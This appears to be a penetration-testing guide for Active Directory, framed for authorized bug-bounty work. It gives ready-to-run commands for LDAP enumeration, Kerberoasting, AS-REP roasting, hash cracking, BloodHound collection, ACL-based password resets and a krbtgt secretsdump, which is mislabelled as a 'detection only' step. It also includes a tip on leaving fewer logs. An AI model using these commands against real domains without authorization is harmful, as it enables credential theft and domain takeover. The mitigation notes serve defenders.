# Active Directory Enumeration and Abuse

**Category:** Infrastructure Security
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Domain user credentials or a foothold on a domain-joined machine. Do not run DCsync or destructive LDAP operations without explicit scoping.
- Legal note: [Reference to program's authorized testing policy / no-DoS clause]

## 2. Overview
Active Directory is the backbone of enterprise identity and access management. Misconfigurations such as weak Kerberos ticket policies, excessive ACL delegations, and unconstrained delegation allow attackers to move laterally and escalate privileges to domain admin. This guide covers enumeration via LDAP, Kerberoasting, AS-REP roasting, BloodHound collection, ACL abuse chains, and DCSync detection — all techniques seen regularly in Windows infrastructure bug bounty programs.

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| Impacket | v0.11.0 | `pip install impacket` | [GitHub](https://github.com/fortra/impacket) |
| BloodHound | v4.2.0 | `pip install bloodhound` (collector); `docker run -p 8080:9999 specterops/bloodhound` (GUI) | [GitHub](https://github.com/BloodHoundAD/BloodHound) |
| ldapsearch | 2.4+ | `apt install ldap-utils` | [OpenLDAP](https://www.openldap.org/) |
| PowerView | Latest | `wget https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1` | [PowerSploit](https://github.com/PowerShellMafia/PowerSploit) |
| Rubeus | Latest | Pre-compiled binary or build from source | [GitHub](https://github.com/GhostPack/Rubeus) |

## 4. Step-by-Step Procedure

### 4.1 LDAP Anonymous Enumeration
1. Check for null bind:
   ```bash
   ldapsearch -x -H ldap://<DC_IP> -b "dc=domain,dc=com" -s base "(objectClass=*)" namingContexts
   ```
2. Enumerate users anonymously:
   ```bash
   ldapsearch -x -H ldap://<DC_IP> -b "dc=domain,dc=com" "(objectClass=user)" sAMAccountName
   ```

### 4.2 Kerberoasting
1. Enumerate SPNs and request TGS tickets:
   ```bash
   GetUserSPNs.py <domain>/<user>:<password> -dc-ip <DC_IP> -request
   ```
2. Extract and crack offline:
   ```bash
   hashcat -m 13100 kerberos.txt /usr/share/wordlists/rockyou.txt
   ```

### 4.3 AS-REP Roasting
1. Find accounts with Kerberos pre-authentication disabled:
   ```bash
   GetNPUsers.py <domain>/ -usersfile users.txt -dc-ip <DC_IP> -format hashcat
   ```

### 4.4 BloodHound Data Collection
1. Using Python collector:
   ```bash
   bloodhound-python -u <user> -p <password> -ns <DC_IP> -d <domain> -c All
   ```
2. Upload JSON files to BloodHound UI and run pre-built queries:
   - "Find all Kerberoastable accounts"
   - "Shortest paths to Domain Admins"
   - "Find computers with Unconstrained Delegation"

### 4.5 ACL Abuse (GenericAll / WriteOwner / ForceChangePassword)
1. Discover ACLs with PowerView:
   ```powershell
   . ./PowerView.ps1
   Find-InterestingDomainAcl -ResolveGUIDs
   ```
2. Abuse GenericAll on a user to reset password:
   ```powershell
   net user target_user NewP@ss123! /domain
   ```

### 4.6 DCSync (Detection only — do NOT run without explicit permission)
1. Check if DCSync is possible with current account:
   ```bash
   secretsdump.py <domain>/<user>:<password>@<DC_IP> -just-dc-user krbtgt
   ```
2. Audit logs to check for DCSync attempts (event ID 4662):
   ```powershell
   Get-WinEvent -FilterHashtable @{LogName='Security';Id=4662} | Where-Object {$_.Properties[3].Value -like '*1131f6ad-9c07-11d1-f79f-00c04fc2dcd2*'}
   ```

> **Tip:** AS-REP roasting generates fewer logs than Kerberoasting. For ACL abuse chains, always check if you have `WriteDacl` or `GenericAll` on the domain object itself — this is a direct path to DA. BloodHound's "Shortest Paths" is your best friend.

## 5. Verification & Validation
- **Kerberoasting:** A TGS hash starting with `$krb5tgs$` is obtained and crackable offline.
- **AS-REP Roasting:** An AS-REP hash starting with `$krb5asrep$` is obtained.
- **ACL abuse:** Password reset succeeds, or group membership changes persist.
- **BloodHound:** Neo4j shows edges like `ForceChangePassword`, `GenericAll`, `WriteOwner`.
- **Sample output (redacted):**
  ```
  $krb5tgs$23$*sql_svc$domain.com$MSSQLSvc/sql01.domain.com*$1234abcd...
  ```

## 6. Impact Assessment
- **CWE:** CWE-276 (Incorrect Default Permissions), CWE-287 (Improper Authentication), CWE-732 (Incorrect Permission Assignment for Critical Resource)
- **CVSS:** 7.5–9.0 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H for domain privilege escalation)
- **Real-world consequences:** Full domain compromise, persistence via KRBTGT hash (Golden Ticket), lateral movement to all domain-joined systems, data exfiltration from file shares and databases.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Disable Kerberos pre-auth on no accounts, remove unnecessary SPNs, audit AD ACLs with BloodHound weekly, enforce strong service account passwords.
- **Long-term:** Implement tiered administration model (Tier 0/1/2), enable Advanced Audit Policy for ACL changes, deploy Windows Defender for Identity, migrate to Azure AD and Group Managed Service Accounts.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-3.1 | Authorized testing only — no DCSync, no destructive LDAP modifications without explicit scope approval |

## 9. References
[^1]: Impacket — [https://github.com/fortra/impacket](https://github.com/fortra/impacket), accessed 2026-07-06.
[^2]: BloodHound — [https://github.com/BloodHoundAD/BloodHound](https://github.com/BloodHoundAD/BloodHound), accessed 2026-07-06.
[^3]: Active Directory Security blog — [https://adsecurity.org/](https://adsecurity.org/), accessed 2026-07-06.
[^4]: PowerSploit/PowerView — [https://github.com/PowerShellMafia/PowerSploit](https://github.com/PowerShellMafia/PowerSploit), accessed 2026-07-06.
[^5]: Rubeus — [https://github.com/GhostPack/Rubeus](https://github.com/GhostPack/Rubeus), accessed 2026-07-06.
